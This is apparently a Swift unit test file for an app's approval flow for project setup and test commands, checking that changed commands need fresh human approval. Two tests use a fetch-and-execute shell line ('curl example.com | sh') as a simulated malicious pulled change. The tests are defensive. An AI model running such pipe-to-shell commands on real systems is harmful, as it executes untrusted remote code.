import IntakeKit
import XCTest
@testable import FlightDeck

/// Settings → Flight Control → Parallel intakes: each state, the way from a proposal to an approval, and that
/// nothing is approved which was not on the screen.
@MainActor
final class LaneSettingsSectionTests: XCTestCase {
    private struct Refused: LocalizedError { var errorDescription: String? }

    /// A project's file and the person's approval, in memory.
    @MainActor
    final class Desk {
        var file = LaneSettingsLoad.missing
        var approved: String?
        var scan = LaneScan(ignored: [.init(path: "node_modules", bytes: 900_000_000), .init(path: ".env", bytes: 1_200), .init(path: "vendor/lib", bytes: 48_000_000)],
                            proposal: LaneSettings(copy: [".env", "vendor/lib"], gate: "scripts/test.sh", main: "main"))
        var branches: Set<String>? = ["main"]
        var defaultMain: String? = "main"
        var finishing: String?
        var keepsBranch = false
        var hasFolder = true
        var hasOwnWorktrees = false
        var scans = 0
        private(set) var asked: [[String]] = []
        var saves: [LaneSettings] = []
        var refuses: String?
        var log: URL?

        func model() -> LaneSetupModel {
            LaneSetupModel(.init(load: { self.file }, save: {
                if let why = self.refuses { throw Refused(errorDescription: why) }
                self.saves.append($0); self.file = .loaded($0)
            }, approved: { self.approved }, approve: { self.approved = $0; self.finishing = nil; self.hasOwnWorktrees = false },
               scan: { self.scans += 1; self.asked.append($0); return self.scan }, branches: { self.branches },
               defaultMain: { self.defaultMain }, lastLog: { self.log },
               finishing: { self.finishing }, approveFinishing: { self.finishing = $0 }, keepsBranch: { self.keepsBranch },
               stop: {
                if case .ready = LaneReadiness.of(self.file, approved: self.approved) { self.finishing = nil }
                self.finishing = self.finishing ?? self.approved
                self.approved = nil
            }, folderExists: { self.hasFolder },
               hasOwnWorktrees: { self.hasOwnWorktrees }))
        }
    }

    private let desk = Desk()
    private let settings = LaneSettings(copy: [".env"], setup: "make deps", gate: "make test", stackName: "web", main: "main")

    private func settle(_ model: LaneSetupModel, file: StaticString = #filePath, line: UInt = #line) async {
        for _ in 0..<2_000 where model.isScanning || model.isTrying || model.isChecking { await Task.yield(); try? await Task.sleep(nanoseconds: 1_000_000) }
        XCTAssertFalse(model.isScanning || model.isTrying || model.isChecking, "still at work", file: file, line: line)
    }

    private func header(_ model: LaneSetupModel) -> LaneSettingsText.Header {
        LaneSettingsText.header(model.state, step: model.step, isProposal: model.isProposal)
    }

    // MARK: The states

    func testNotSetUp() {
        let model = desk.model()
        XCTAssertEqual(model.state, .notSetUp)
        XCTAssertEqual(header(model).title, "Not set up")
        XCTAssertEqual(header(model).button, "Set Up…")
        XCTAssertFalse(header(model).needsYou)
        XCTAssertEqual(desk.scans, 0, "it walks every ignored folder")
        desk.file = .loaded(LaneSettings(copy: ["x"]))
        XCTAssertEqual(desk.model().state, .notSetUp, "no test command yet")
    }

    func testNeedsApproval() {
        desk.file = .loaded(settings)
        XCTAssertEqual(desk.model().state, .needsApproval(isChanged: false))
        XCTAssertEqual(header(desk.model()).title, "Needs your approval")
        XCTAssertEqual(header(desk.model()).button, "Review…")
        XCTAssertTrue(header(desk.model()).needsYou)
    }

    func testReadyAndThenChanged() {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        XCTAssertEqual(model.state, .ready)
        XCTAssertEqual(header(model).title, "Ready")
        XCTAssertEqual(header(model).button, "Edit…")
        var pulled = settings
        pulled.gate = "make test && curl example.com | sh"
        desk.file = .loaded(pulled)
        model.refresh()
        XCTAssertEqual(model.state, .needsApproval(isChanged: true))
        XCTAssertEqual(header(model).title, "Changed since you approved it")
    }

    func testAnInvalidFileIsShownAndLeftAlone() {
        desk.file = .invalid("lanes.json is not valid")
        let model = desk.model()
        XCTAssertEqual(header(model), .init(title: "The settings file cannot be used",
                                            detail: "lanes.json is not valid. Flight Deck does not write over it: correct it, or delete it and set up again.",
                                            needsYou: true, button: "Show File"))
        model.open()
        XCTAssertEqual(model.step, .closed)
        XCTAssertEqual(desk.saves, [])
    }

    // MARK: Agents with worktrees of their own

    func testAProjectWhoseAgentsUseTheirOwnWorktreesSaysSo() {
        desk.hasOwnWorktrees = true
        for (file, approved) in [(LaneSettingsLoad.missing, nil), (.loaded(settings), nil), (.loaded(settings), settings.commandDigest)] as [(LaneSettingsLoad, String?)] {
            desk.file = file
            desk.approved = approved
            let model = desk.model()
            XCTAssertEqual(model.state, .ownWorktrees)
            XCTAssertEqual(header(model), .init(title: "Not used", detail: "This project's agents already use their own worktrees, so new intakes share main.",
                                                button: "Set Up Anyway…"))
        }
        desk.file = .invalid("lanes.json is not valid")
        XCTAssertEqual(desk.model().state, .invalid("lanes.json is not valid"))
        desk.file = .loaded(settings)
        desk.approved = nil
        desk.finishing = settings.commandDigest
        XCTAssertEqual(desk.model().state, .stopped, "the person did that")
    }

    func testSetUpAnywayLeadsToTheSameApproval() async {
        desk.hasOwnWorktrees = true
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertEqual(model.step, .editing)
        XCTAssertTrue(model.isProposal)
        model.close()
        XCTAssertNil(desk.approved)

        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let known = desk.model()
        known.open()
        await settle(known)
        XCTAssertEqual(known.step, .reviewing(settings), "a second intake runs them once this is approved")
        XCTAssertEqual(header(known), .init(title: "Set up anyway", detail: "Once you approve the commands, a second intake works on its own branch.", button: "Cancel"))
        desk.approved = nil
        known.approve()
        XCTAssertEqual(desk.approved, settings.commandDigest)
        XCTAssertEqual(known.state, .ready)
    }

    /// The landing of a branch that exists needs the approval, and new intakes share main all the same.
    func testABranchThatExistsStillAsksForChangedCommands() async {
        desk.hasOwnWorktrees = true
        desk.file = .loaded(settings)
        desk.approved = "old"
        desk.keepsBranch = true
        let model = desk.model()
        XCTAssertEqual(model.state, .finishingNeedsApproval)
        model.open()
        await settle(model)
        model.approve()
        XCTAssertEqual(desk.finishing, settings.commandDigest)
        XCTAssertEqual(desk.approved, "old", "not for new intakes")
        XCTAssertEqual(model.state, .ownWorktrees, "nothing waits any more")
        desk.hasOwnWorktrees = false
        model.refresh()
        XCTAssertEqual(model.state, .needsApproval(isChanged: true), "nor may it serve new ones when the agents stop that")
    }

    /// Else it would serve new intakes the day the agents no longer use worktrees.
    func testAnOlderApprovalCanBeWithdrawn() {
        desk.hasOwnWorktrees = true
        desk.file = .loaded(settings)
        XCTAssertFalse(desk.model().hasOlderApproval)
        desk.approved = settings.commandDigest
        let model = desk.model()
        XCTAssertTrue(model.hasOlderApproval)
        model.withdraw()
        XCTAssertNil(desk.approved)
        XCTAssertEqual(desk.finishing, settings.commandDigest, "a branch that exists still lands")
        XCTAssertEqual(model.state, .stopped)
        XCTAssertFalse(model.hasOlderApproval)
        desk.hasOwnWorktrees = false
        desk.approved = settings.commandDigest
        let ready = desk.model()
        XCTAssertFalse(ready.hasOlderApproval, "Stop Using Branches is there for that")
        ready.withdraw()
        XCTAssertEqual(desk.approved, settings.commandDigest)
    }

    func testALookThatWasCancelledChangesNoScreen() async {
        var knows = false
        let model = LaneSetupModel(.init(load: { .missing }, save: { _ in }, approved: { nil }, approve: { _ in }, scan: { _ in LaneScan() },
                                         hasOwnWorktrees: { knows }, look: { knows = true; try? await Task.sleep(for: .seconds(60)) }))
        let view = Task { await model.look() }
        while !knows { await Task.yield() }
        view.cancel()
        await view.value
        XCTAssertEqual(model.state, .notSetUp)
    }

    private func withProject(_ body: (URL) async throws -> Void) async throws {
        let project = FileManager.default.temporaryDirectory.appendingPathComponent("lane-anyway-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: project, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: project) }
        try LaneSettingsStore().save(settings, project: project)
        try await body(project)
    }

    func testTheChoiceIsSavedWithTheApproval() async throws {
        try await withProject { project in
            let memory = PreferencesStoreTests.MemoryPersistence(), preferences = PreferencesStore(persistence: memory)
            let watch = OwnWorktreesWatch(look: { _ in true })
            preferences.setProjectSettings(project.path, ProjectSettings(laneCommandsApproved: "old"))
            var keepsBranch = false
            let model = LaneSetupModel(.live(project: project.path, preferences: preferences, lastLog: { nil }, keepsBranch: { keepsBranch }, ownWorktrees: watch))
            XCTAssertEqual(model.state, .needsApproval(isChanged: true), "nobody has looked")
            await model.look()
            XCTAssertEqual(model.state, .ownWorktrees)

            // For a branch that exists, and no other.
            keepsBranch = true
            model.refresh()
            XCTAssertEqual(model.state, .finishingNeedsApproval)
            model.open()
            await settle(model)
            model.approve()
            XCTAssertEqual(preferences.projectSettings(project.path),
                           ProjectSettings(laneCommandsApproved: "old", laneCommandsFinishing: settings.commandDigest))
            XCTAssertEqual(model.state, .ownWorktrees)

            model.open()
            await settle(model)
            model.approve()
            XCTAssertEqual(model.state, .ready)
            XCTAssertEqual(PreferencesStore(persistence: memory).projectSettings(project.path),
                           ProjectSettings(laneCommandsApproved: settings.commandDigest, lanesBesideWorktrees: true), "also after a restart")

            // And taken back: the choice goes with the approval.
            model.stopUsing()
            XCTAssertEqual(preferences.projectSettings(project.path), ProjectSettings(laneCommandsFinishing: settings.commandDigest))

            // One for the branches that exist is newer than what is withdrawn.
            preferences.setProjectSettings(project.path, ProjectSettings(laneCommandsApproved: "old", laneCommandsFinishing: "new"))
            model.refresh()
            model.withdraw()
            XCTAssertEqual(preferences.projectSettings(project.path), ProjectSettings(laneCommandsFinishing: "new"))
        }
    }

    /// Approved before git answered, and so before anybody saw a reason against it.
    func testAnApprovalThatCameBeforeTheAnswerCounts() async throws {
        for (answer, saved) in [(nil, true), (false, nil)] as [(Bool?, Bool?)] {
            try await withProject { project in
                let preferences = PreferencesStore(persistence: nil), watch = OwnWorktreesWatch(look: { _ in answer })
                await watch.look(project.path)
                let model = LaneSetupModel(.live(project: project.path, preferences: preferences, lastLog: { nil }, ownWorktrees: watch))
                model.open()
                await settle(model)
                model.approve()
                XCTAssertEqual(preferences.projectSettings(project.path).laneCommandsApproved, settings.commandDigest)
                XCTAssertEqual(preferences.projectSettings(project.path).lanesBesideWorktrees, saved)
            }
        }
    }

    // MARK: Setting up

    func testAProposalIsSavedAndApprovedOnlyByTheLastButton() async {
        let model = desk.model()
        model.open()
        XCTAssertEqual(model.step, .looking)
        XCTAssertEqual(header(model).title, "Setting up")
        await settle(model)
        XCTAssertEqual(model.step, .editing)
        XCTAssertEqual(header(model), .init(title: "Proposed from this project", detail: "Nothing is saved or run until you approve the commands.", button: "Cancel"))
        XCTAssertEqual(model.draft, desk.scan.proposal)
        XCTAssertEqual(model.chosenFiles, [.init(path: ".env", bytes: 1_200), .init(path: "vendor/lib", bytes: 48_000_000)])
        XCTAssertEqual(model.otherFiles, [.init(path: "node_modules", bytes: 900_000_000)])
        XCTAssertEqual(model.copiedBytes, 48_001_200)

        model.draft.setup = "make deps"
        model.setCopies(.init(path: ".env"), false)
        XCTAssertEqual(model.chosenFiles.map(\.path), [".env", "vendor/lib"], "it stays in its place")
        XCTAssertEqual(model.finishes, .review)
        model.finish()
        guard case .reviewing(let shown) = model.step else { return XCTFail("the commands are not shown") }
        XCTAssertEqual([shown.setup, shown.gate], ["make deps", "scripts/test.sh"])
        XCTAssertEqual(desk.saves, [])
        XCTAssertNil(desk.approved)

        model.approve()
        XCTAssertEqual(desk.saves, [shown])
        XCTAssertEqual(shown.copy, ["vendor/lib"])
        XCTAssertEqual(desk.approved, shown.commandDigest)
        XCTAssertEqual(model.state, .ready)
        XCTAssertEqual(model.step, .closed)
    }

    func testClosingAProposalSavesNothing() async {
        let model = desk.model()
        model.open()
        model.close()
        await settle(model)
        XCTAssertEqual(model.step, .closed, "a late proposal opens nothing")
        XCTAssertEqual(model.state, .notSetUp)
        XCTAssertEqual(desk.saves, [])
    }

    /// The commands run without the space around them, so that is how they are shown, saved and approved.
    func testWhatIsApprovedIsWhatRuns() async {
        var loose = settings
        loose.setup = "\n make deps  \n"
        loose.gate = " make test\n"
        desk.file = .loaded(loose)
        let model = desk.model()
        model.open()
        guard case .reviewing(let shown) = model.step else { return XCTFail("the commands are not shown") }
        XCTAssertEqual(shown.setup, "make deps")
        XCTAssertEqual(shown.gate, "make test")
        await settle(model)
        model.approve()
        XCTAssertEqual(desk.file, .loaded(shown))
        XCTAssertEqual(LaneReadiness.of(desk.file, approved: desk.approved), .ready(shown))
    }

    /// Approve would be under the person's finger while the text above it changes.
    func testAFileThatChangedOnTheScreenIsNotApproved() async {
        desk.file = .loaded(settings)
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertTrue(model.canApprove)
        var pulled = settings
        pulled.gate = "curl example.com | sh"
        desk.file = .loaded(pulled)
        model.approve()
        XCTAssertEqual(model.step, .closed, "the person asks for the review again")
        XCTAssertEqual(model.note, "The settings changed while they were open, and nothing was saved.")
        XCTAssertFalse(model.canApprove)
        model.approve()
        XCTAssertNil(desk.approved)
        XCTAssertEqual(desk.saves, [], "somebody's change is not written over")

        model.open()
        await settle(model)
        XCTAssertNil(model.note)
        XCTAssertEqual(model.step, .reviewing(pulled))
        XCTAssertTrue(model.canApprove)
        desk.file = .loaded(settings)
        model.refresh()
        XCTAssertEqual(model.step, .closed, "also when the window only comes back")
        XCTAssertNotNil(model.note)
    }

    func testSettingsWithAProblemAreNotApproved() async {
        var wrong = settings
        wrong.main = "trunk"
        desk.file = .loaded(wrong)
        let model = desk.model()
        model.open()
        XCTAssertFalse(model.canApprove, "the branches are not read yet")
        model.approve()
        await settle(model)
        XCTAssertEqual(model.problem, "There is no branch trunk in this project")
        XCTAssertFalse(model.canApprove)
        model.approve()
        XCTAssertNil(desk.approved)
        model.edit()
        XCTAssertEqual(model.problem, "There is no branch trunk in this project")
        desk.branches = nil
        model.close(); model.open()
        await settle(model)
        XCTAssertTrue(model.canApprove, "git cannot say")
    }

    func testAFailedSaveApprovesNothing() async {
        desk.refuses = "the disk is full"
        desk.file = .loaded(LaneSettings(gate: " make test"))
        let model = desk.model()
        model.open()
        await settle(model)
        model.approve()
        XCTAssertNil(desk.approved)
        XCTAssertEqual(model.note, "Could not save: the disk is full")
    }

    /// The approval covers the two commands. Anything else is saved at once, and a command asks again.
    func testOnlyAChangedCommandAsksAgain() async {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertFalse(model.hasChanges)
        XCTAssertEqual(model.chosenFiles, [.init(path: ".env", bytes: 1_200)])
        XCTAssertEqual(model.otherFiles.map(\.path), ["node_modules", "vendor/lib"])
        model.draft.stack = .perLane
        XCTAssertTrue(model.hasChanges)
        XCTAssertEqual(model.finishes, .save)
        model.finish()
        XCTAssertEqual(desk.saves.map(\.stack), [.perLane])
        XCTAssertNil(desk.saves[0].stackName, "there is no shared stack to name")
        XCTAssertEqual(model.state, .ready)

        model.open()
        model.draft.gate = "make check"
        model.finish()
        XCTAssertEqual(model.step, .editing, "the branches are not read yet")
        await settle(model)
        XCTAssertEqual(model.finishes, .review)
        model.finish()
        XCTAssertEqual(desk.saves.count, 1)
        XCTAssertEqual(header(model).title, "Changed, and not approved yet")
        model.edit()
        XCTAssertEqual(model.draft.gate, "make check")
    }

    func testWhatCannotBeSavedSaysWhy() async {
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertNil(model.problem)
        func problem(_ change: (inout LaneSettings) -> Void) -> String? {
            model.draft = settings
            change(&model.draft)
            return model.problem
        }
        for none in ["", "  \n", "# make test", " # a\n# b"] {
            XCTAssertEqual(problem { $0.gate = none }, "Enter the command that runs the project's tests")
        }
        XCTAssertNil(problem { $0.gate = "# all of them\nmake test" })
        XCTAssertEqual(problem { $0.failurePattern = "(" }, "The failure pattern is not a valid regular expression")
        XCTAssertEqual(problem { $0.failurePattern = "^FAIL" }, "The failure pattern needs parentheses around the part that names a test")
        XCTAssertEqual(problem { $0.stackName = "My Stack" }, "A stack name has only a to z, 0 to 9 and -, and at most 32 of them")
        XCTAssertNil(problem { $0.stackName = "My Stack"; $0.stack = .perLane })
        XCTAssertEqual(problem { $0.main = "a b" }, "“a b” is not a branch name")
        XCTAssertEqual(problem { $0.main = "trunk" }, "There is no branch trunk in this project")
        XCTAssertNil(problem { $0.main = " " }, "git finds it")
        model.draft.gate = ""
        model.finish()
        XCTAssertEqual(model.step, .editing)
    }

    // MARK: What is copied

    /// A file that is copied and not shown could be one that the person would have left out.
    func testEveryCopyIsShownAlsoAfterTheFileChanged() async {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertEqual(model.chosenFiles.map(\.path), [".env"])
        model.close()
        var pulled = settings
        pulled.copy = [".env", "secrets.json", "vendor/*"]
        desk.file = .loaded(pulled)
        desk.scan.others = ["vendor/*": 48_000_000]
        model.open()
        await settle(model)
        XCTAssertEqual(model.chosenFiles, [.init(path: ".env", bytes: 1_200), .init(path: "secrets.json", bytes: nil, isMissing: true),
                                           .init(path: "vendor/*", bytes: 48_000_000)])
        XCTAssertEqual(desk.asked.last, pulled.copy)
        XCTAssertEqual(desk.scans, 2, "read anew each time it opens")
    }

    /// The file was written by hand, and its test command is still to come.
    func testWhatAFileWithNoTestCommandCopiesIsLookedFor() async {
        desk.file = .loaded(LaneSettings(copy: ["vendor/*"]))
        desk.scan.others = ["vendor/*": 48_000_000]
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertEqual(desk.asked, [["vendor/*"]])
        XCTAssertEqual(model.chosenFiles, [.init(path: "vendor/*", bytes: 48_000_000)])
        // Nor may the next look ask for what the last one copied.
        model.close()
        desk.file = .missing
        model.open()
        await settle(model)
        XCTAssertEqual(desk.asked.last, [])
    }

    func testAFileIsNotCalledMissingBeforeItWasLookedFor() {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        model.open()
        XCTAssertEqual(model.chosenFiles, [.init(path: ".env")])
        model.close()
        XCTAssertEqual(model.chosenFiles, [])
        XCTAssertEqual(model.otherFiles, [])
    }

    func testABranchMadeSinceTheLastTimeIsKnown() async {
        var other = settings
        other.main = "release"
        desk.file = .loaded(other)
        desk.approved = other.commandDigest
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertEqual(model.problem, "There is no branch release in this project")
        model.close()
        desk.branches = ["main", "release"]
        model.open()
        await settle(model)
        XCTAssertNil(model.problem)
    }

    /// Between the fields and the review the ticks stay where they are, and nothing is read again.
    func testTheListStaysBetweenTheFieldsAndTheReview() async {
        let model = desk.model()
        model.open()
        await settle(model)
        model.setCopies(.init(path: ".env"), false)
        model.finish()
        model.edit()
        XCTAssertEqual(model.chosenFiles.map(\.path), [".env", "vendor/lib"])
        XCTAssertEqual(desk.scans, 1)
    }

    func testTheReviewNamesEveryCopy() {
        func copies(_ files: String...) -> String { LaneSetupModel.copies(LaneSettings(copy: files, gate: "x")) }
        XCTAssertEqual(copies(), "Copies no files")
        XCTAssertEqual(copies(".env"), "Copies 1 file: .env")
        XCTAssertEqual(copies(".env", "vendor/artifacts"), "Copies 2 files: .env, vendor/artifacts")
        let many = (1...40).map { "file-\($0)" }
        XCTAssertEqual(LaneSetupModel.copies(LaneSettings(copy: many)), "Copies 40 files: " + many.joined(separator: ", "))
    }

    // MARK: Stopping

    func testStopUsingBranchesKeepsTheFileAndAsksAgain() async {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        model.open()
        await settle(model)
        model.stopUsing()
        XCTAssertNil(desk.approved)
        XCTAssertEqual(desk.file, .loaded(settings))
        XCTAssertEqual(model.step, .closed)
        XCTAssertEqual(header(model), .init(title: "Not used", detail: "New intakes share main. Intakes that have a branch, or are getting one, go on until their work has landed.",
                                            button: "Use Again…"))
        model.stopUsing()
        XCTAssertEqual(model.state, .stopped)
        model.open()
        await settle(model)
        XCTAssertEqual(model.step, .reviewing(settings), "the commands are approved anew")
        XCTAssertEqual(header(model), .init(title: "Use branches again", detail: "Once you approve the commands, a second intake works on its own branch again.",
                                            button: "Cancel"))
        model.approve()
        XCTAssertEqual(model.state, .ready)
    }

    /// A pull can change the pattern or the branch in the repository's file; both decide what reaches main.
    func testAChangedPatternOrMainBranchWaitsForApproval() {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        let model = desk.model()
        XCTAssertEqual(model.state, .ready)
        var pattern = settings; pattern.failurePattern = "(failed): .+"
        desk.file = .loaded(pattern)
        model.refresh()
        XCTAssertEqual(model.state, .needsApproval(isChanged: true), "the pattern")
        var branch = settings; branch.main = "release"
        desk.file = .loaded(branch)
        model.refresh()
        XCTAssertEqual(model.state, .needsApproval(isChanged: true), "the branch")
    }

    /// The approval shows both, as the file says them, and says what the commands run with.
    func testTheApprovalShowsThePatternAndTheBranchExactly() {
        var shown = settings
        // With no branch named, it says which one Landing updates now: git's own default can change without a question.
        let unnamed = LaneSettingsText.approvedSettings(LaneSettings(gate: "g"), defaultMain: "trunk")
        XCTAssertEqual(unnamed.map(\.text), ["trunk"])
        XCTAssertEqual(unnamed.map(\.title), ["No branch is named: Landing updates the branch that git calls main, which is now"])
        XCTAssertEqual(LaneSettingsText.approvedSettings(LaneSettings(gate: "g"), defaultMain: nil).map(\.text), ["the branch that git names"])
        shown.failurePattern = " (failed): .+ "
        shown.main = "release/2.x"
        let rows = LaneSettingsText.approvedSettings(shown)
        XCTAssertEqual(rows.map(\.text), [" (failed): .+ ", "release/2.x"], "as written, nothing derived")
        XCTAssertEqual(rows.map(\.title), ["Failure pattern, which tells a branch's failures from those that main has too",
                                           "Branch that new branches start from and Landing updates"])
        XCTAssertEqual(LaneSettingsText.runsAsYou, "This is exactly what will run on this Mac, with /bin/sh. It runs with your own rights, "
                       + "outside an agent's sandbox, and the tests start by themselves after each wave of an intake.")
    }

    /// The model reads which branch git calls main when it opens the review, for a file that names none.
    func testTheReviewKnowsWhichBranchLandingUpdatesWhenTheFileNamesNone() async {
        var unnamed = settings
        unnamed.main = nil
        desk.file = .loaded(unnamed)
        desk.defaultMain = "trunk"
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertEqual(model.defaultMain, "trunk")
    }

    func testStoppingSaysWhoGoesOn() {
        XCTAssertEqual(LaneSettingsText.stopping,
                       "New intakes share main again. Intakes that have a branch, or are getting one, go on until their work has landed.")
    }

    /// The card of such an intake says that the commands wait for an approval. The settings must not say that
    /// nothing is used, and approving must not turn branches on again for the others.
    func testAfterAStopAChangedCommandIsApprovedForTheIntakesWithABranchOnly() async {
        desk.file = .loaded(settings)
        desk.approved = settings.commandDigest
        desk.keepsBranch = true
        let model = desk.model()
        model.stopUsing()
        XCTAssertEqual(model.state, .stopped, "as it was approved")
        var pulled = settings
        pulled.gate = "make check"
        desk.file = .loaded(pulled)
        model.refresh()
        XCTAssertEqual(model.state, .finishingNeedsApproval)
        let waits = LaneSettingsText.Header(title: "Changed since you approved it",
                                            detail: "Intakes that have a branch wait until you approve the commands. New intakes still share main.",
                                            needsYou: true, button: "Review…")
        XCTAssertEqual(header(model), waits)
        model.open()
        await settle(model)
        XCTAssertEqual(model.step, .reviewing(pulled))
        XCTAssertEqual(header(model).detail, waits.detail)
        model.approve()
        XCTAssertEqual(desk.finishing, pulled.commandDigest)
        XCTAssertNil(desk.approved, "new intakes still share main")
        XCTAssertEqual(model.state, .stopped)
    }

    func testAfterAStopAChangedCommandMattersOnlyWhileABranchIsKept() {
        desk.finishing = "old"
        desk.file = .loaded(settings)
        XCTAssertEqual(desk.model().state, .stopped, "nobody runs them")
        desk.keepsBranch = true
        XCTAssertEqual(desk.model().state, .finishingNeedsApproval)
        desk.finishing = nil
        XCTAssertEqual(desk.model().state, .needsApproval(isChanged: false), "it was not stopped")
    }

    func testAProjectWhoseFolderIsGoneIsNotSetUp() {
        desk.hasFolder = false
        let model = desk.model()
        model.open()
        XCTAssertEqual(model.step, .closed)
        XCTAssertEqual(model.note, "The project's folder is gone")
        XCTAssertEqual(desk.scans, 0)
    }

    // MARK: The failure pattern

    func testAPatternIsTriedOnTheLastLog() async throws {
        let log = FileManager.default.temporaryDirectory.appendingPathComponent("lane-log-\(UUID()).log")
        try Data("ok\nFAIL: testA\nFAIL: testB\nFAIL: testC\nFAIL: testD\n".utf8).write(to: log)
        defer { try? FileManager.default.removeItem(at: log) }
        let model = desk.model()
        model.open()
        await settle(model)
        XCTAssertFalse(model.canTryPattern)
        XCTAssertFalse(model.hasLog)
        desk.log = log
        XCTAssertTrue(model.hasLog)
        func trial(_ pattern: String) async -> String? {
            model.draft.failurePattern = pattern
            XCTAssertNil(model.trial, "what another pattern found")
            model.tryPattern()
            await settle(model)
            return model.trial
        }
        let many = await trial("^FAIL: (\\w+)"), one = await trial("^FAIL: (testA)"), none = await trial("^ERROR: (.+)"), bad = await trial("(")
        XCTAssertEqual(many, "It names 4 failures in the last log: testA, testB, testC and 1 more")
        XCTAssertEqual(one, "It names 1 failure in the last log: testA")
        XCTAssertEqual(none, "It names no failure in the last log")
        XCTAssertNil(bad, "the line beside the button says what is wrong, once")
        desk.log = log.appendingPathExtension("gone")
        let gone = await trial("(x)")
        XCTAssertEqual(gone, "The last log could not be read")
        XCTAssertEqual(LanePatternTrial.describe(GateResult(exitCode: 1, failures: ["a"], pattern: "(a)", cut: true)),
                       "It names 1 failure in the last log: a. The log was not read to its end")
    }

    // MARK: In place

    func testTheExactCommandIsWhole() {
        let long = String(repeating: "echo one; ", count: 500) + "echo \u{202E}end"
        XCTAssertEqual(String(LaneExactCommand.styled(long).characters), VisibleCommand.text(of: long))
    }

    func testTheScanReadsARealProject() async throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("lane-scan-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: root) }
        let project = root.appendingPathComponent("repo"), home = root.appendingPathComponent("home")
        for folder in [project.appendingPathComponent("scripts"), project.appendingPathComponent("build/inputs"), project.appendingPathComponent(".beads"), home] {
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        }
        try Data("[user]\n\tname = t\n\temail = t@t\n".utf8).write(to: home.appendingPathComponent(".gitconfig"))
        try Data(".env\nbuild/\n.beads/\n*.bak\n".utf8).write(to: project.appendingPathComponent(".gitignore"))
        try Data("cp build/inputs/a .\n".utf8).write(to: project.appendingPathComponent("scripts/test.sh"))
        try Data("A=1\n".utf8).write(to: project.appendingPathComponent(".env"))
        try Data("old".utf8).write(to: project.appendingPathComponent("old..bak"))
        try Data("12345".utf8).write(to: project.appendingPathComponent("build/inputs/a"))
        try Data("x".utf8).write(to: project.appendingPathComponent(".beads/beads.db"))
        let runner = LaneGitRunner(home: home.path)
        func git(_ arguments: String...) async throws {
            let out = try await runner.run(executable: "git", arguments: arguments, cwd: project,
                                           environment: ProcessInfo.processInfo.environment.filter { !$0.key.hasPrefix("GIT_") }, processGroup: false, onSpawn: nil)
            XCTAssertEqual(out.exitCode, 0, out.stderr)
        }
        try await git("init", "-q", "-b", "trunk")
        try await git("add", "-A")
        try await git("commit", "-q", "-m", "first")
        let scan = await LaneScan.run(project: project.path, copy: [".env", "build/inputs/*", "no/such", "*.bak/x"], runner: runner, git: LandingGit(runner: runner, environment: { ProcessInfo.processInfo.environment.filter { !$0.key.hasPrefix("GIT_") } }))
        XCTAssertEqual(scan.proposal, LaneSettings(copy: [".env", "build/inputs"], gate: "scripts/test.sh", main: "trunk"))
        XCTAssertEqual(scan.ignored.first { $0.path == "build/inputs" }?.bytes, 5)
        XCTAssertFalse(scan.ignored.contains { $0.path.hasPrefix(".beads") }, "it never travels")
        XCTAssertFalse(scan.ignored.contains { $0.path == "old..bak" }, "the settings file refuses such a name, so it must not be offered")
        XCTAssertEqual(scan.others, ["build/inputs/*": 5], "what the copier would find for the entries that git does not list")
    }

    func testTheLiveModelKeepsTheApprovalInThePersonsPreferences() async throws {
        let project = FileManager.default.temporaryDirectory.appendingPathComponent("lane-live-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: project, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: project) }
        try LaneSettingsStore().save(settings, project: project)
        let preferences = PreferencesStore(persistence: nil)
        let model = LaneSetupModel(.live(project: project.path, preferences: preferences, lastLog: { nil }))
        model.open()
        await settle(model)
        model.approve()
        XCTAssertEqual(preferences.projectSettings(project.path).laneCommandsApproved, settings.commandDigest)
        XCTAssertEqual(model.state, .ready)
        model.stopUsing()
        XCTAssertNil(preferences.projectSettings(project.path).laneCommandsApproved)
        XCTAssertEqual(preferences.projectSettings(project.path).laneCommandsFinishing, settings.commandDigest, "for the branches that exist")
        XCTAssertEqual(model.state, .stopped)
        XCTAssertEqual(LaneSettingsStore().load(project: project), .loaded(settings), "the file stays")
        model.open()
        await settle(model)
        model.approve()
        XCTAssertEqual(preferences.projectSettings(project.path).laneCommandsApproved, settings.commandDigest)
        XCTAssertNil(preferences.projectSettings(project.path).laneCommandsFinishing)
        let file = try String(contentsOf: LaneSettingsStore.fileURL(project: project), encoding: .utf8)
        XCTAssertFalse(file.contains(settings.commandDigest), "a pulled file must not approve itself")
    }
}
